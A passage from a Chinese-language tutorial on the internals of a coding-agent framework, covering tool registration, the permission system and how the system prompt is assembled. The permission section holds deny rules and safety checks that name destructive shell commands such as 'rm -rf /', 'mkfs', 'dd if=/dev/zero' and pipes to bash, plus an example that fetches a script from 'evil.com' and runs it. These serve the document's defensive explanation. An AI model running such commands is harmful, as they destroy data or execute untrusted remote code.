    BashTool(),
    ...33 个
])
loop = AgentLoop(config, registry, ...)
```

> 每个工具是一个类实例。注册表就是一个字典：`{"Edit": EditTool实例, "Read": ReadTool实例, ...}`。

---

#### 第 3 步：registry.py 把工具实例拆成"给 LLM 看的"格式

[tools/registry.py:38-51](tools/registry.py#L38-L51)：

```python
# registry.py
class ToolRegistry:
    def __init__(self):
        self._tools = {}             # 内部存工具的字典

    def get_all(self):
        return list(self._tools.values())   # self._tools —— 就是自己的字典

def get_tool_schemas(self):
    schemas = []
    for tool in self.get_all():            # 遍历 31 个实例
        schemas.append({
            "name": tool.name,             # "Edit"
            "description": tool.description, # "Perform exact string..."
            "input_schema": tool.input_schema(), # {type:"object", properties:{...}}
        })
    return schemas
```

> 为什么多了这一步？Tool 对象除了 name/description/schema 还有 `call()` 和权限标记——那些是给 Agent Loop 用的，不是给 LLM 看的。这一步把"给 LLM 看的"拆出来变成纯 JSON，"给 Agent Loop 用的"留在对象里。

---

#### 第 4 步：loop.py 把工具列表塞进 API 请求

[agent/loop.py:120](agent/loop.py#L120) → [agent/loop.py:665-695](agent/loop.py#L665-L695)：

```python
# loop.py
class AgentLoop:
    def __init__(self, config, tool_registry, ...):
        self.tool_registry = tool_registry   # ← 存到 self 上，在这个类的任何方法里都能用

    async def run(self, user_message):
        tools = self.tool_registry.get_tool_schemas()  #  33 个工具 dict

    async def _execute_tool(self, tool_use, context):
        tool = self.tool_registry.get(tool_use.name)   # ← 这里也要用

# _call_llm() 里:
response = await client.messages.create(
    model="deepseek-v4-pro",
    messages=[{"role":"user","content":"读取 src/main.py，把 PORT 从 3000 改成 8080"}],
    tools=tools,    # ← 33 个工具全在这，每次 LLM 调用都传
)
```

> tools 列表每次 LLM 调用都作为参数传入。LLM 看到这 33 个描述，自己判断该用哪个。

---

#### 第 5 步：LLM 看了所有 description，自己选 Edit

LLM 收到 33 个工具的描述后，内部推理（训练出的能力，不是代码逻辑）：

```
"用户要改文件内容 →
  Read  描述说 'Reads a file' → 只能读不能改 → 排除
  Write 描述说 'Creates or overwrites' → 需要整文件替换 → 太粗暴 → 排除
  Edit  描述说 'Perform exact string replacement' → 正是我需要的 → 选 Edit"
```

LLM 返回：

```json
{
  "type": "tool_use",
  "name": "Edit",
  "input": {"file_path": "src/main.py", "old_string": "PORT = 3000", "new_string": "PORT = 8080"}
}
```

> **关键点：LLM 选工具的决策全部基于 description。** 如果两个工具的 description 太像（比如 Edit 和 Write 的描述都含 "modify files"），LLM 就可能选错。这也是为什么每个工具的 description 需要精确描述边界。

---

#### 第 6 步：Agent Loop 根据 LLM 的选择去注册表找工具执行

[agent/loop.py:699-775](agent/loop.py#L699-L775)：

```python
tool = self.tool_registry.get("Edit")    # 从注册表取出 EditTool 实例
input_data = {
    "file_path": "src/main.py",
    "old_string": "PORT = 3000",
    "new_string": "PORT = 8080",
}                                        # ← LLM 给的，"做什么"
context = ToolUseContext(...)            # ← Agent Loop 给的，"在哪做"

result = await tool.call(input_data, context)  # 执行
```

> 两个参数分开发：`input_data` 来自 LLM（操作目标），`context` 来自 Agent Loop（运行环境：工作目录、对话历史、取消信号）。工具只关心 input_data 里的东西，context 是基础设施。

---

#### 第 7 步：结果追加到消息列表，LLM 下一轮能看到

[agent/loop.py:481](agent/loop.py#L481)：

```python
context.messages.append({
    "role": "user",     # ← 工具结果是 user 角色
    "content": [{"type":"tool_result", "tool_use_id":"toolu_xxx",
                 "content":"Edited src/main.py: 1 replacement(s)"}]
})
# 下一轮 LLM 看到: "[Tool Result] Edited src/main.py: 1 replacement(s)"
```

---

#### 整条链回顾

```
edit_tool.py                main.py              registry.py           loop.py
name="Edit"         ──→  registry.register()  ──→ get_tool_schemas() ──→ client.messages.create()
description="..."         EditTool实例            [{name:"Edit",...}]     [tools = self.tool_registry.get_tool_schemas(),
input_schema()={...}                             只是为了获取参数给llm看    model="..."，messages="..."]
call()={执行代码}
                                                                          │
                                                                          ▼
                                                                       LLM 自己选 Edit
                                                                          │
                                                                          ▼
                                                                 loop.py: tool.call(input_data, context)
                                                                          │
                                                                          ▼
                                                                  edit_tool.py: call() 执行
```
### 3. Permission System — Bash "sudo apt install nginx"（default 模式）⭐⭐⭐⭐⭐

**第 3 步：`settings.json` 配规则（全局默认 + 项目覆盖合并）→ `loader.py` 读为 ToolPermissionContext → `context.py` 规则→模式→安全检查 三步决策 → `engine.py` 跑 PermissionRequest hook → `cli_handler.py` 终端交互 → 用户选"永久允许"写回项目 `settings.json`**

所属文件：`permissions/loader.py` — `load_settings()` → `_parse_rules()`
        `permissions/context.py` — `has_permissions_to_use_tool()` → `check_rule_based_permissions()` → `_tool_safety_check()`
        `permissions/cli_handler.py` — `handle_interactive_permission()` → `parse_permission_command()`

`load_settings()` 分层加载 settings.json——先读全局默认（mini-agent 框架自带的 settings.json），再读项目目录的 settings.json，合并（mode 项目优先、rules 追加、hooks 合并）。`has_permissions_to_use_tool()` 先跑规则检查（deny > ask > 安全检查），规则没意见再跑模式转换（bypass/plan/dontAsk/acceptEdits），最后还是 ask 就走 hook → CLI 交互。用户选"永久允许"时 `persist_permissions()` 写回项目 settings.json 持久化。

---

#### 第 1 步：settings.json 里用户定义规则

[settings.json](settings.json)：

```json
{
  "permissions": {
    "mode": "default",
    "rules": {
      "allow": [
        "Read", "Glob", "Grep", "WebSearch", "WebFetch",
        "TodoWrite", "TaskOutput",
        "Bash:git status", "Bash:git diff", "Bash:git log",
        "Bash:ls", "Bash:dir"
      ],
      "deny":  ["Bash:rm -rf /", "Bash:sudo", "Bash:chmod 777"],
      "ask":   ["Bash", "Write", "Edit", "NotebookEdit", "Agent", "TaskStop", "EnterPlanMode"]
    }
  },
  "hooks": {
    "PermissionRequest": [{
      "matcher": "Bash",
      "hooks": [{
        "type": "command",
        "command": "python .claude/hooks/permission_request.py",
        "timeout": 10
      }]
    }]
  }
}
```

---

#### 第 2 步：loader.py 读 settings.json，翻译成内存结构

[permissions/loader.py:29-44](permissions/loader.py#L29-L44)：

```python
def load_settings(project_root):
    with open("settings.json") as f:
        settings = json.load(f)

    mode = PermissionMode(settings["permissions"]["mode"])     # "default"
    allow_rules = {"projectSettings": ["Read", "Glob", ...]}   # allow 规则列表
    deny_rules  = {"projectSettings": ["Bash:rm -rf /", ...]}  # deny 规则列表
    ask_rules   = {"projectSettings": ["Bash", "Write", ...]}  # ask 规则列表
    hook_configs = [HookConfig(matcher="Bash", command="python ...", timeout_ms=10000)]

    return ToolPermissionContext(mode, allow_rules, deny_rules, ask_rules, ...), hook_configs
```

加载结果存在 `ToolPermissionContext` 对象里，全程使用。

---

##### 非交互场景：mode 选错会让所有写操作失败

上面那份是 mini-agent 自己的 `settings.json`，`mode` 是 `default`——写操作会走到第 3 步的终端交互确认。这在你手动敲命令时没问题，但**脚本化/非交互跑的时候会出事**。

第 17 章的综合演示第一次跑就踩了这个坑：所有写操作被拒，Agent 反复重试后放弃，报告说「权限系统在等一个回复，但收到的是空字符串」。原因是 `handle_interactive_permission()` 从 stdin 读输入，非交互环境读到 `''`，解析不出 allow/deny，**fail-closed 一律拒绝**。

所以演示项目用的是这份（[demo-project-a/settings.json]）：

```json
{
  "permissions": {
    "mode": "acceptEdits",
    "rules": {
      "allow": ["Read", "Glob", "Grep", "TodoWrite", "TaskOutput", "Agent",
                "Bash:ls", "Bash:dir", "Bash:git status"],
      "deny":  ["Bash:rm -rf /", "Bash:sudo", "Bash:curl"],
      "ask":   ["WebFetch", "WebSearch"]
    }
  }
}
```

`acceptEdits` 只对 `Edit`/`Write` 这两个工具、且原本判定为 `ask` 的情况生效，还要再跑一次 `_tool_safety_check` 才放行（[permissions/context.py:154-165](permissions/context.py#L154-L165)）。**deny 规则完全不受影响**——`Bash:sudo`、`Bash:curl` 照样被拒。

这是「规则先跑、模式后调」的分工（[permissions/context.py:110-119](permissions/context.py#L110-L119)）：

```python
rule_result = await check_rule_based_permissions(...)   # ① deny > ask > 安全检查
decision = rule_result if rule_result is not None else _apply_mode_and_allow_rules(...)
# ② 模式转换只作用于 decision 是 ask 的情况
```

所有模式转换（bypass / plan / dontAsk / acceptEdits）的判断条件里都有 `isinstance(decision, PermissionAskDecision)` —— **它们只能改写"要问用户"的那些，改不了已经 deny 的**。

> 连 `bypassPermissions` 也不例外，源码注释写得很直白：「deny 规则不可绕过, 但 ask → allow」（[permissions/context.py:121-131](permissions/context.py#L121-L131)）。而且被标记 `bypass_immune` 的危险命令（`rm -rf /`、`| bash`、输出重定向等）即使在 bypass 模式下也必须问用户。**放宽 mode 从来不等于放弃防线。**

---

#### 第 3 步：_execute_tool() 拦截 → _check_permission() 调度 → 内部走三个阶段

`_execute_tool()` 是 Agent Loop 工具执行的入口。权限检查是它的第三道关卡——前面还有参数校验和 PreToolUse hook。

[agent/loop.py:699-775](agent/loop.py#L699-L775) — 外层：四道关卡的顺序：

```python
async def _execute_tool(self, tool_use, context):
    # ① 参数校验 —— 参数都不合法，没必要惊动 hook 和权限系统
    validation_error = await self._validate_tool_input(tool, input_data, context)
    if validation_error is not None:
        return (tool, ToolResult(f"InputValidationError: {validation_error}", is_error=True))

    # ② PreToolUse hook —— hook 可以直接阻止
    pre_result = await self._run_pre_tool_use_hook(tool_name, input_data, tool_use.id)
    if pre_result is not None and pre_result.behavior == "deny":
        return (tool, ToolResult(f"Hook blocked: {pre_result.message}", is_error=True))

    # ③ 权限检查 —— 从这里进入权限系统
    if self.permission_context is not None:
        permission_result = await self._check_permission(tool_name, input_data)
        if behavior == "deny":
            return (tool, ToolResult(f"Permission denied: {message}", is_error=True))
        elif behavior == "allow" and updated_input is not None:
            input_data = updated_input        # 权限系统可以改写参数

    # ④ 三关都过 → 执行工具
    result = await tool.call(input_data, context)
```

> 顺序不是随意的。校验放最前面，因为非法参数根本不该走到后面；hook 在权限之前，因为 hook 是用户自定义的拦截层，优先级高于通用权限规则。四道关卡任何一道拦下，都以 `is_error=True` 的 tool_result 回填给模型——而不是抛异常（见第 16 章）。

[agent/loop.py:848-903](agent/loop.py#L848-L903) — 内层：调度逻辑。`_check_permission()` 只做调度，具体逻辑全在子函数里：

```python
async def _check_permission(self, tool_name, input_data):
    decision = await self.permission_context.check_permission(tool_name, input_data)
    # ↑ 阶段 A: 规则检查 + 模式转换 → allow / deny / ask

    if decision.behavior in ("allow", "deny"):
        return decision   # ← 有结论了，直接返回

    if isinstance(decision, PermissionAskDecision):
        hook_result = await self.permission_context.run_hooks(tool_name, input_data)
        # ↑ 阶段 B: ask 时先跑 hook 脚本试试自动决策
        if hook_result and hook_result.behavior in ("allow", "deny"):
            return hook_result   # ← hook 决策了，不打扰用户

    return await handle_interactive_permission(...)
    # ↑ 阶段 C: hook 也没决策 → 终端弹窗问用户
```

**调用链一目了然：**

```
_execute_tool()                    [agent/loop.py]
  └── _check_permission()          [agent/loop.py]  ← 调度层
        ├── check_permission()     [permissions/context.py]  ← 阶段 A
        ├── run_hooks()            [permissions/context.py → hooks.py]  ← 阶段 B
        └── handle_interactive_permission()  [permissions/cli_handler.py]  ← 阶段 C
```

下面按三个阶段逐一展开。

---

**阶段 A：check_permission() → 三步决策树 + 模式转换**

这里做的是：**拿工具名和输入参数，和用户配置的规则、代码内置的安全名单逐一比对。**

[permissions/context.py:52-91](permissions/context.py#L52-L91)：

```python
async def check_rule_based_permissions(tool_name, tool_input, context):
    # 先提取"可以用来匹配规则"的字符串
    # Bash → 取 command 字段（如 "sudo apt install nginx"）
    # Edit/Write → 取 file_path 字段（如 "src/main.py"）
    content = _extract_rule_content(tool_name, tool_input)

    # 步骤 1a: deny 规则
    deny = _check_rules(tool_name, content, context.always_deny_rules, DENY)
    if deny: return deny
```

> 这一步做的事：**遍历 settings.json 的 permissions.rules.deny 列表，看有没有匹配的。**
> 比如 deny 里有 `"Bash:rm -rf /"`，当前命令是 `"rm -rf /"` → 匹配 → 直接返回 deny。
> 如果 deny 规则不匹配（比如当前命令是 `"sudo apt install nginx"`）→ 继续下一步。
> **deny 优先级最高，任何模式都不能绕过。**

```python
    # 步骤 1b: ask 规则
    ask = _check_rules(tool_name, content, context.always_ask_rules, ASK)
    if ask: return ask
```

> 遍历 settings.json 的 permissions.rules.ask 列表。
> 比如 ask 里有 `"Bash"`（不带冒号后缀），当前工具是 Bash → 匹配 → 返回 ask。
> **命中就停！** 如果这里匹配了，步骤 1c 直接跳过，不会执行。
> 这种 ask 的 `bypass_immune=False`，可以被 bypassPermissions 模式跳过。

```python
    # 步骤 1c: 工具安全检查
    safety = _tool_safety_check(tool_name, tool_input)
    if safety: return safety
```

> **只有 1a 和 1b 都没匹配时，才到这一步。** 这里不是用户配置的规则，是代码里写死的安全判断。

**步骤 1c 内部（同样命中即停）** — [permissions/context.py:328-441](permissions/context.py#L328-L441)：

```python
def _tool_safety_check(tool_name, tool_input):
    if tool_name == "Bash":
        command = tool_input["command"]

        # deny: 极度危险 → 代码直接拒绝，不问用户
        if command.startswith(("mkfs", "dd if=/dev/zero")):
            return PermissionDenyDecision(message="工具拒绝执行")
```

> `mkfs` 是格式化磁盘，`dd if=/dev/zero` 是覆写磁盘为全零。
> 这类操作没有任何理由允许——LLM 可能是被误导或幻觉了，直接拒绝。

```python
        # ask(immune): 危险操作 → 必须确认
        # bypass_immune=True 意味着即使 bypassPermissions 模式也必须问
        if command.startswith(("sudo", "chmod 777", "rm -rf /")):
            return PermissionAskDecision(bypass_immune=True)
```

> `sudo` 是以 root 权限执行，`chmod 777` 给所有人读写执行权限。
> 这些操作不直接拒绝——用户可能真的要 sudo 装软件——但**必须让用户看一眼**。
> `bypass_immune=True` 就是这个意思：你说"信任 LLM"，但我们觉得你还得看一眼。

```python
        if "| bash" in command or "| sh" in command:
            return PermissionAskDecision(bypass_immune=True)
```

> 管道到 bash：把来源不明的内容直接送给 shell 执行。
> 比如 `cat somefile | bash`——你不会想手滑执行一个未知脚本。

```python
        if (("curl" in command or "wget" in command) and "|" in command):
            return PermissionAskDecision(bypass_immune=True)
```

> 从网络下载脚本并立即执行，比如 `curl evil.com/script.sh | bash`。
> 很多合法工具也这样安装（Rust、nvm），但代码无法判断 URL 是不是合法的——不确定的事，问用户。

```python
        if ">" in command:
            return PermissionAskDecision(bypass_immune=True)
```

> 输出重定向可能覆盖或篡改现有文件。`echo "evil" > important_file.txt`。

```python
        # allow: 只读命令 → 代码确认安全，直接放行
        if command.startswith(("ls", "cat", "echo", "git status", "pwd", "whoami")):
            return PermissionAllowDecision()
```

> `ls` 列出文件、`cat` 读取内容（无管道）、`echo` 输出文本、`git status` 查看状态。
> 这些都是纯只读操作，不会修改任何东西——安全，直接放行。

```python
    return None  # 不认识的命令，没意见
```

> 返回 None 的意思是"规则和工具安全检查都没意见，交给模式和 allow 规则决定"。

**三步决策的核心逻辑：顺序执行、命中即停。** 不是"三步全跑完再比哪个优先级最高"——deny 命中了，ask 和工具检查根本不跑。这也是为什么 deny 规则写在函数最前面：越危险的判断越早做。

---

> 三步决策跑完得到 ask 后，还要看当前模式要不要覆盖它。模式和规则检查在同一个 `has_permissions_to_use_tool()` 函数里——先跑三步决策，再跑模式转换。

**模式转换逻辑：**

三步决策跑完后，如果结果是 ask（用户规则说的或工具安全检查说的），还要看**当前模式**要不要覆盖它。

[permissions/context.py:99-177](permissions/context.py#L99-L177)：

```python
async def has_permissions_to_use_tool(tool_name, tool_input, context):
    # 先跑三步决策
    rule_result = await check_rule_based_permissions(tool_name, tool_input, context)
    if rule_result:
        decision = rule_result       # 规则有意见 → 用规则的结果
    else:
        decision = _apply_mode_and_allow_rules(...)  # 规则没意见 → 走 allow 规则和默认 ask

    # 拿到决策后，检查模式要不要改它：
```

> 以下四种模式转换，只有**当前决策是 ask** 时才会触发。deny 和 allow 已经定了，不转换。

```python
    # bypassPermissions + 普通 ask → allow
    if context.mode == BYPASS_PERMISSIONS and decision 是 ask 且 非immune:
        return allow
```

> 用户说"完全信任 LLM"——普通 ask（bypass_immune=False）直接放行。
> 但 bypass_immune=True 的 ask（步骤 1c 返回的那些）**不转换**——sudo、管道到 bash、敏感路径，必须问。

```python
    # plan + 非只读工具 + ask → deny
    if context.mode == PLAN and 工具 非只读 and decision 是 ask:
        return deny
```

> 计划模式：只允许 Read/Grep/Glob 这类只读操作。Write/Edit/Bash 的问询直接变拒绝。

```python
    # dontAsk + ask → deny
    if context.mode == DONT_ASK and decision 是 ask:
        return deny
```

> 用户说"别问我，不确定的事直接拒绝"——把 ask 变成 deny。

```python
    # acceptEdits + Edit/Write + ask → 重新安全检查
    if context.mode == ACCEPT_EDITS and 工具 in (Edit,Write) and decision 是 ask:
        重新调用 _tool_safety_check(tool_name, tool_input)
        安全 → allow   # 不是敏感文件，放行
        危险 → ask     # 敏感文件（.git/、.env...），还是得问
```

> 这一步的 ask 来源是**用户规则**（步骤 1b），不是工具安全检查（步骤 1c）。
> acceptEdits 的意思是"编辑类操作跳过用户规则，只信代码的安全判断"。大部分编辑直接放行，只拦真正危险的文件。default 模式每次编辑都弹窗，用户很烦
> 所以这里重新跑一次 `_tool_safety_check`：


---

---

**阶段 B：run_hooks() — 先别问用户，跑自动脚本试试**

权限系统拿到 ask 决策后，不直接弹窗——先试试能不能自动处理。

**调用链：** `loop.py` → `context.py run_hooks()` → `hooks/engine.py execute_hooks()` → 子进程

[permissions/context.py:492-544](permissions/context.py#L492-L544) — context.py 这边的入口：

```python
async def run_hooks(self, tool_name, tool_input):
    # 调用 hooks 引擎，拿回一个异步生成器
    from hooks import HookEvent, HookInput, execute_hooks
    async for hook_result in execute_hooks(
        HookEvent.PERMISSION_REQUEST, hook_input, self.hook_matchers, ...
    ):
```

> `execute_hooks` 是一个**异步生成器**——它每拿到一个 hook 的决策就 yield 出来，context.py 这边 async for 逐个收。

```python
        if hook_result.behavior == "allow":
            return await self._handle_hook_allow(...)
```

> hook 说 allow → context.py 多做三件事然后返回 allow：
> 1. 如果 hook 返回了 `updated_permissions`（建议持久化的规则），写入 settings.json
> 2. 记录审计日志（`_log_decision`）
> 3. 返回标准化的 `PermissionAllowDecision`
>
> 这三件事 hooks.py 不做——它只管"跑脚本拿到 raw 结果"。
> context.py 多这一层，是为了把权限业务逻辑收敛在一个地方。

```python
        elif hook_result.behavior == "deny":
            self._log_decision(...)
            return PermissionDenyDecision(...)
```

> hook 说 deny → 记录日志，直接返回拒绝。

```python
    return None   # 所有 hook 都没决策，交还给 loop.py 进入 CLI
```

[hooks/engine.py:33-98](hooks/engine.py#L33-L98) — hooks/engine.py 这边实际跑脚本：

```python
async def execute_hooks(event, hook_input, hook_matchers, ...):
    # 第一步：筛出匹配当前工具的 hook
    matching = [hm for hm in hook_matchers if _matcher_matches(hm.matcher, match_query)]
```

> 不是所有 hook 都跑——只跑 `matcher` 和当前工具名对得上的。
> 比如 `matcher: "Bash"` 的 hook，只在 Bash 工具触发时跑；Edit 工具触发时不跑。
> 没有匹配的 hook → 直接 return，生成器为空 → context.py 收到 None → 进 CLI。

```python
    for hook in matching:
        # 第二步：启动子进程
        proc = await asyncio.create_subprocess_shell(
            hook.command,        # 就是 settings.json 里配的那条命令
            stdin=PIPE,          # 准备往子进程写东西
            stdout=PIPE          # 准备从子进程读东西
        )
```

> `hook.command` 是用户在 settings.json 里配的，比如 `"python .claude/hooks/permission_request.py"`。
> `stdin=PIPE` 意味着可以通过管道往子进程写数据。
> `stdout=PIPE` 意味着可以从子进程读数据。

```python
        # 第三步：把工具信息写成 JSON，塞进子进程的 stdin
        stdout, _ = await proc.communicate(input=json_bytes)
```

> 这一步把工具名、操作内容、权限模式全部序列化成 JSON，通过 stdin 传给子进程：
>
> ```json
> {"tool_name":"Bash","tool_input":{"command":"sudo apt install nginx"},"permission_mode":"default",...}
> ```
>
> `proc.communicate()` 做完三件事：写 stdin → 等进程结束 → 读 stdout。
> 有超时限制（settings.json 里配的 `timeout_ms`），超时了直接杀进程。

```python
        # 第四步：解析子进程的 stdout
        data = json.loads(stdout)
```

> 子进程的标准输出被解析为 JSON。子进程有三个选择：
> - `{"behavior": "allow"}` → 自动放行
> - `{"behavior": "deny", "message": "原因"}` → 自动拒绝
> - `""`（空字符串）→ 不表态，交给人判断

```python
        if data.get("behavior") in ("allow", "deny"):
            yield HookResult(behavior=data["behavior"])
            return   # 第一个有效决策就停，不跑后续 hook
```

> 如果这个 hook 做出了决策（allow 或 deny），后面配置的 hook 就不跑了。
> 这和规则检查的"命中即停"是同一个逻辑——多个 hook 按配置顺序排列，谁先决策谁说了算。

**hooks/engine.py 和 PermissionContext 各自的分工：**

| | hooks/engine.py | context.py run_hooks() |
|---|---|---|
| 做什么 | 筛选 hook → 启动子进程 → 传 JSON → 读 stdout → 返回 raw 结果 | 收 raw 结果 → 标准化为 PermissionDecision → 持久化权限 → 记审计日志 |
| 不知道什么 | 这个决策最终怎么用、要不要持久化 | 子进程具体怎么跑的、超时怎么处理的 |

---

---

**阶段 C：cli_handler.py — hooks 没决策，终端弹窗问用户**

hooks 全部跑完都没人决策 → `run_hooks()` 返回 None → loop.py 进入 CLI 交互。

[permissions/cli_handler.py:31-100](permissions/cli_handler.py#L31-L100)：

```python
# 1. 终端打印权限请求
print("=" * 60)
print("  权限请求: Bash")
print("  命令: sudo apt install nginx")
print("  回复: 1/允许一次  2/永久允许  3/拒绝")
print("=" * 60)

# 2. 等用户输入
user_input = input()

# 3. 解析用户回复
decision = parse_permission_command(user_input)
```

> `parse_permission_command` 只是简单的字符串匹配——把用户输入的 `"1"` / `"y"` / `"允许"` / `"2"` / `"永久允许"` / `"3"` / `"n"` / `"拒绝"` 翻译成结构化的 `{"allowed": True/False, "rule": "always"|None}`。

```python
# 4. 用户选 2（永久允许）→ 写 settings.json
if rule == "always":
    rule_str = "Bash:sudo"    # 工具名:命令前缀
    permission_context.persist_permissions("Bash:sudo", "allow")
```

> `persist_permissions` 做的事：
> 1. 打开 settings.json
> 2. 在 `permissions.rules.allow` 数组末尾追加 `"Bash:sudo"`
> 3. 写回文件
>
> 如果 settings.json 不存在（比如文件被删了），回退到写内存 session 规则。

```python
# 5. 返回 allow 决策
return PermissionAllowDecision()
```

> loop.py 收到 allow → 执行 `tool.call()` → Bash 真正执行 `sudo apt install nginx`。
> 下次启动时，settings.json 里有 `"Bash:sudo"` 了 → 步骤 2b: allow 规则直接放行 → 不再弹窗。

---

#### 整条权限链回顾


settings.json 配规则 ──→ loader.py 加载到内存 ──→ context.py 三步决策
                                                    │
                                            先读settings用户权限
                                     ┌──────────────┼──────────────┐
                                     ▼              ▼              ▼
                                   deny           allow           ask
                                    │              │              │
                                    │              │         has_permissions_to_use_tool()工具权限
                                    │              │              │
                                    │              │         模式转换: bypass/plan/dontAsk/acceptEdits
                                    │              │              │
                                    │              │         ┌────┴────┐
                                    │              │         ▼         ▼
                                    │              │       allow     ask（仍）
                                    │              │         │         │
                                    ▼              ▼         ▼         ▼
                              返回 deny      返回 allow    直接返回  run_hooks()
                              （不执行）     （执行工具）               │
                                                          ┌─────────┼─────────┐
                                                          ▼         ▼         ▼
                                                       hook allow hook deny  无决策
                                                          │         │         │
                                                          ▼         ▼         ▼
                                                      返回 allow 返回 deny  cli_handler.py
                                                                           │
                                                                     用户选 1/2/3
                                                                           │
                                                                     ┌─────┼─────┐
                                                                     ▼     ▼     ▼
                                                                   allow  allow deny
                                                                  (一次) (永久→写文件)



---

### 4. Prompt Builder — 启动时 build() 拼出系统提示 ⭐⭐⭐⭐⭐

**第 4 步：`builder.py` build() → 7 段静态 section + 13 段动态 section + CLAUDE.md 注入 + 记忆注入 → join 成 system prompt → 传给 API**

所属文件：`prompt/builder.py` — `PromptBuilder.build()` → `_get_simple_intro_section()` → `_compute_simple_env_info()` → `_load_memory_prompt()`
        `claude_md/loader.py` — `ClaudeMdLoader.build_section()`

`build()` 按顺序拼接 7 段静态提示（角色→系统→任务→安全→工具→语气→效率），然后动态插入 env_info、CLAUDE.md 内容、session 恢复摘要、MCP/Agent/Worktree/ToolSearch 工具引导段。CLAUDE.md 通过 `ClaudeMdLoader.build_section()` 格式化，记忆通过 `MemoryRecall.get_memory_section()` 注入。最终字符串直接作为 Anthropic API 的 `system` 参数。

---

#### 第 1 步：build_everything() 创建 PromptBuilder，把所有数据源传进去

[main.py:160-164](main.py#L160-L164)：

```python
prompt_builder = PromptBuilder(
    registry,              # 知道有哪些工具可用 → 告诉 LLM "用 Read 而不是 cat"
    skill_loader,          # 知道有哪些技能已加载 → 告诉 LLM "你可以调 code-review"
    memory_store,          # 记忆文件路径 → 告诉 LLM "你有持久化记忆系统"
    claude_md_loader,      # CLAUDE.md 加载器 → 注入用户和项目指令
    session_resume,        # 会话恢复管理器 → 注入上次对话摘要
)
```

> PromptBuilder 自己不产生数据。它是一个**收集器**——把各个组件的数据收上来，拼在一起。所有数据源在创建时注入，build() 只负责排版。

---

#### 第 2 步：Agent Loop 调用 build()，传入当前对话的上下文

[agent/loop.py:116](agent/loop.py#L116)：

```python
sp = self.prompt_builder.build(user_message, model_id=self.config.model_id)
```

> 每次对话只调一次 build()，生成的系统提示在整个对话期间不变。
> 只有两个参数是"这次的"：用户说了什么（用于检索相关记忆）、当前模型名（用于环境信息）。

---

#### 第 3 步：build() 内部 — 组装全部 13 段动态 + 7 段静态

[prompt/builder.py:373-381](prompt/builder.py#L373-L381)：

```python
static_sections = [
    _get_simple_intro_section(),
    _get_simple_system_section(),
    _get_simple_doing_tasks_section(),
    _get_actions_section(),
    _get_using_your_tools_section(enabled_tool_names),
    _get_simple_tone_and_style_section(),
    _get_output_efficiency_section(),
]
```

> 这 7 段是**硬编码**的，每次对话一字不差。它们定义了 Agent 的"人格"和行为准则。
>
> LLM 为什么会说"让我用 Read 而不是 cat"？不是因为 LLM 自己知道——是 `_get_using_your_tools_section` 告诉它的。

每一段的实际内容（简化）：

```python
# 1. 角色介绍
"You are an interactive agent that helps users with software engineering tasks..."
# → "你是谁"——AI 编程助手，不是通用聊天机器人

# 2. 系统行为
"- All text you output outside of tool use is displayed to the user
 - Tools are executed in a user-selected permission mode..."
# → 规则列表："文本给用户看"、"工具走权限系统"、"上下文自动压缩"

# 3. 任务执行指南
"- Don't add features, refactor code, or make 'improvements' beyond what was asked
 - Don't create helpers, utilities, or abstractions for one-time operations..."
# → 软件工程行为规范：不改没让你改的、不创建不必要的、不过度设计
```

> 为什么要把这些"规范"也写在 prompt 里？因为 LLM 默认会"优化"——你让它改一个 bug，它可能顺便重构整个文件。这些规则告诉 LLM "收着点，只做我让你做的"。

```python
# 4. 安全操作指南
"Carefully consider the reversibility and blast radius of actions.
 对于 git push、rm -rf、删除分支等难逆操作，先确认再执行..."
# → 安全规则："想清楚能不能回退。不确定就问。"

# 5. 工具使用规范
"- 用 Read 而不是 cat
 - 用 Edit 而不是 sed
 - 多个独立工具可以并行调用..."
# → 告诉 LLM 优先用专用工具。LLM 本来可能用 Bash "cat file.py" 来读文件，
#   这段 prompt 告诉它 Read 工具更好。

# 6. 语气和风格
"- 回复简洁
 - 不用 emoji（除非用户要求）
 - 引用代码用 file:line 格式..."

# 7. 输出效率
"直接给答案，不啰嗦。不要'让我来做这个...'，直接做。"
```

> 静态是人格，只存人格
> 每个 Claude Code 实例都用同样的静态规则。而动态段在不同项目（CLAUDE.md 不同）、不同对话（记忆不同）中产出完全不同的系统提示。

---

**阶段 A — 静态部分（7段，硬编码）：**

[prompt/builder.py:373-381](prompt/builder.py#L373-L381) — 7 个固定段，每次对话一字不差。

**阶段 B — 动态部分（逐条判断、有条件就放）：**

`build()` 准备一个 `dynamic_sections` 列表，包含 13 段：

```
基础段（一定存在）:
  工具结果提醒 → 环境信息 → 系统提醒 → hooks → 语言 → 技能 → 记忆说明

工具引导段（新增，一定存在）:
  MCP 工具 → Agent 协作 → Worktree → ToolSearch → 验证/捕获

条件段:
  if CLAUDE.md → insert(0) 插到最前面
  if Session → append 会话摘要
  if Memory → append 检索到的记忆

最后统一 join
```

对应代码 [prompt/builder.py:384-409](prompt/builder.py#L384-L409)：

```python
dynamic_sections = [
    # 提醒 LLM：工具返回的重要信息要记住，可能后面会被清除
    "When working with tool results, write down any important information...",

    # 环境信息
    _compute_simple_env_info(model_id),
    # → "工作目录: e:/xqtd/cc-haha-main
    #    不是 git 仓库
    #    平台: Windows
    #    模型: deepseek-v4-pro"
    # 告诉 LLM 它运行在什么环境里——否则 LLM 不知道自己的文件系统在哪

    # 系统提醒
    _get_system_reminders_section(),
    # → "第一条： 对话过程中系统可能在消息里插 <system-reminder> 标签
    #    （比如提示"权限模式改了"、"技能激活了"）。
    #    不加这句话 LLM 会把它当成用户说的话来理解，然后就困惑了。
    #    第二条： LLM 知道自己有上下文限制，可能不敢做长任务——
    #    "对话太长了会爆"。告诉它"放心，满了系统自动压缩"，
    #    它就不缩手缩脚了。"

    # Hooks 说明
    _get_hooks_section(),
    # → "用户可能配置了 hooks 脚本，在工具调用等事件时自动执行..."

    # 语言适配
    _get_language_section(),
    # → "用户用什么语言提问，你就用什么语言回答"

    # 技能引导
    _get_session_specific_guidance(enabled_tool_names, has_skills),
    # → 如果有技能可用："你可以用 /code-review 调用代码审查..."

    # 记忆（使用说明 + 索引 + 本次检索到的内容）
    _load_memory_prompt(self.memory_recall),
    # → "你有持久化记忆系统，以下是记忆索引..." + MEMORY.md 内容

    # ━━━ 新增：工具引导段（随 Tool Calling 功能块扩充同步添加） ━━━

    # MCP 工具约定
    _get_mcp_section(),
    # → "MCP 工具命名是 mcp__<server>__<tool> 格式，
    #    用 ListMcpResources 发现资源，用 ReadMcpResource 读取，
    #    用 mcp 通用工具调用任意 MCP 工具。
    #    MCP 工具是延迟加载的，用 ToolSearch 发现。"

    # Agent 协作
    _get_agent_collaboration_section(),
    # → "TeamCreate 创建团队 → Agent tool 派队友 →
